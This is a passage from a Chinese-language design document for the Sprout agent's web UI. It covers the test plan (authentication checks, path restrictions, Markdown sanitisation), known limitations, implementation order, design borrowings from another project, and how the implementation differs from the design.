  dist/         # 前端构建产物（只提交 placeholder.html）
cmd/sprout/web.go   # sprout web：装配 app，在 io.Pipe 上跑 rpc.Server，再启动 webui
```

- `internal/webui` 只依赖标准库，不 import `internal/agent`、`internal/rpc`；它需要的会话目录路径由 `cmd/sprout` 传入。
- `internal/rpc` 的三处补充（§4）各自补测试，并同步 `docs/rpc.md`。排队的实现复用 TUI 的规则，取走时机由内核的 `Input.Queued` 决定，服务端只保管队列。
- 测试用 `httptest` 和替身 bridge 两端，不打真实模型：
  - 鉴权：没有 Cookie、令牌不对、`Host` 不对、`Origin` 不对、缺 `X-Sprout` 头分别被拒；`/auth` 种 Cookie 后能访问。
  - bridge：并发的多个 `POST` 各自拿到自己的响应（id 改写正确）；通知广播给所有 SSE 连接；服务端请求被一个标签页回答后其他标签页收到 `resolved`。
  - 快照：一轮进行中新连上的 SSE 先收到快照，快照 + 之后的实时消息 = 从头看到的完整事件；`Last-Event-ID` 在缓冲内只补发缺的，超出时重发快照。
  - `/api/files`：`..`、绝对路径、符号链接、`sessions/` 以外、非图片扩展名都被拒。
  - 静态文件：没有构建前端时返回占位页；单页应用回退不吞掉 `/api/*` 的 404。
- 前端：vitest 测 reducer 与 Markdown 净化（`<script>`、`onerror`、`javascript:` 链接、远程图片）。
- CI 增加一个 job：`pnpm --dir web install --frozen-lockfile`、`pnpm --dir web test`、`pnpm --dir web build`。Go 的三平台 job 不需要 Node。

## 9. 已知限制与以后

- **一个 WebUI 实例只有一个活动会话**：所有标签页看到同一个会话，不能一个标签页在 A 会话里跑、另一个同时在 B 会话里跑。
  要并行，可以在 bridge 后面按会话起多个 `sprout serve` 子进程（§3 的分层就是为这个留的），届时再设计会话与标签页的对应、MCP 连接是否共享。
- **设置不是文件编辑器**：不提供任意路径读写，也不在页面内改写 Hooks、认证信息或内置工具配置。
- **没有 HTTPS 与多用户**：只面向本机或可信局域网。
- **快照按会话文件重放**：新标签页里看到的历史和 `/resume` 一样，看不到子代理的中间过程（只有报告与用量），这一点和 TUI 恢复会话相同。
- **每轮结束读一次会话文件**：会话很长（几十 MB）时会有可感知的延迟。真遇到再改成增量维护。

## 10. 实现顺序

1. `internal/rpc` 的三处补充（图片数据、`turn/queue` / `turn/unqueue`、`session/current`）及测试、文档。
2. `internal/webui` 后端：鉴权与校验、bridge、SSE、静态文件占位页、`/api/files`；`sprout web` 命令。用 `curl` 能走通对话。
3. 前端骨架：pnpm 项目、协议类型、fetch 与 SSE 连接、reducer 与快照、对话区与输入框，能完整聊一轮。
4. 工具卡片、子代理与后台任务、思维链、Markdown 与代码高亮、图片粘贴拖拽、每轮统计。
5. 会话侧栏与会话树、模型与思考档位、压缩、排队条、elicitation / sampling 对话框。
6. `tools/release` 与 CI 接入前端构建，`README.md`、`docs/cli.md`、`TODOS.md` 同步。

每一步单独提交，跑通 `go build` / `go test` / `go vet`（有前端改动时再加 `pnpm --dir web test` 与 `build`）。

## 11. 从 sproutai-web 借鉴的

| 借鉴 | 怎么用到 Sprout |
| --- | --- |
| 后端把 agent 事件用 SSE 广播给所有标签页，中途连上时补发这一轮已有的事件 | bridge 的广播与快照（§3.1、§4.3），改成以会话文件为准的历史 + 本轮暂存 |
| `go:embed` 把前端打进可执行文件 | §3.2，另加没构建时的占位页；开发时改用 Vite 代理（§7.4），不读磁盘上的 dist |
| 排队条、运行阶段提示、斜杠命令菜单、会话列表、导出菜单、连续工具调用折叠 | §7 的组件，按 Sprout 的事件重写，不搬代码 |
| Vite + TypeScript + CSS Modules，marked + highlight.js | 直接更新原生 DOM，另加 DOMPurify 与远程图片拦截 |

不借鉴的：Gin 与 SQLite（§2）、`0.0.0.0` + CORS `*` + 不校验来源（§6）、嵌入字体（§3.2）、网页终端（§1）、一个巨大的 Context 加去重修补（§7.2），
以及 pi 特有的 extension UI、steer / follow-up 区分、agent profiles（Sprout 对应的是排队和子代理类型）。

## 12. 已确认（2026-11-23）

- 默认端口 `3939`。
- `turn/queue` 放进第一版。
- 启动后自动打开浏览器；2026-12-18 起默认允许局域网凭令牌访问（§6.2）。监听地址和自动打开行为可在 `webui.jsonc` 里改（§5.2）。

## 13. 实现与设计的出入

- **没有 `--allow-origin` 命令行参数**：开发时放行 Vite 的来源只写在 `webui.jsonc` 的 `allowOrigins` 里，命令行只有 `--addr` 和 `--open`。
- **状态栏不显示花费**：价格来自 models.dev 缓存，`sprout serve` 目前不把它交给客户端；要显示需要先给 `model/list` 或 `initialize` 加字段。
- **`/技能名 任务` 不展开**：手动触发技能是 TUI 读出技能正文再交给模型，`sprout serve` 没有对应的方法，WebUI 里这样写会作为普通提问发出（模型仍可自己 `read` 技能）。
- **启动提示**：`initialize` 的 `notices` 在顶栏显示数量，点开工作区查看详情，不进会话记录。
- **刚发出的图片**：实时事件里的图片没有落盘路径，前端按提问正文记下发送时的本地预览来显示缩略图；刷新后历史事件带着 `path`，从 `/api/files` 取。
- **速度按事件到达时刻计算**：前端按帧合批处理事件，每个事件仍带自己的到达时刻，免得一帧里到的增量被当成同时生成。
- **会话列表按工作目录分组**：§1 写的是“列表”，实现时改成一次取全部目录的会话（`session/list` 带 `all`），在页面里按 `cwd` 分组：组可折叠（展开状态存在 `localStorage`，默认只展开当前工作目录），每个已知目录的组头都有「+」在该目录开新会话；同名目录在组头补上父目录名，父目录名也相同时显示完整路径。别的目录的会话也能直接恢复。
